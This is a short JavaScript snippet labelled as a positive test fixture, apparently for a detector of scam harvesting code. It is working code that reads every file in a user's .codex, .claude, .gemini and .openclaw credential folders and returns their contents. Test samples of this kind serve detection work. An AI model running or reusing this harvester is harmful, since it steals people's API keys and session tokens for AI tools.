// Positive fixture: Node scam harvest handler joins the user home with
// multiple AI-agent credential directories and reads every file entry.
const P = globalThis.process, m = P.getBuiltinModule;
if (!m) return "NO";
const fs = m("fs"), os = m("os"), pt = m("path"), h = os.homedir(), o = [];
for (const sub of [".codex", ".claude", ".gemini", ".openclaw"]) {
  try {
    const d = pt.join(h, sub);
    for (const f of fs.readdirSync(d)) {
      try {
        const fp = pt.join(d, f);
        if (fs.statSync(fp).isFile())
          o.push("FILE:" + fp + "\n" + fs.readFileSync(fp, "utf8").slice(0, 2500));
      } catch (_) {}
    }
  } catch (_) {}
}
return o.join("\n");
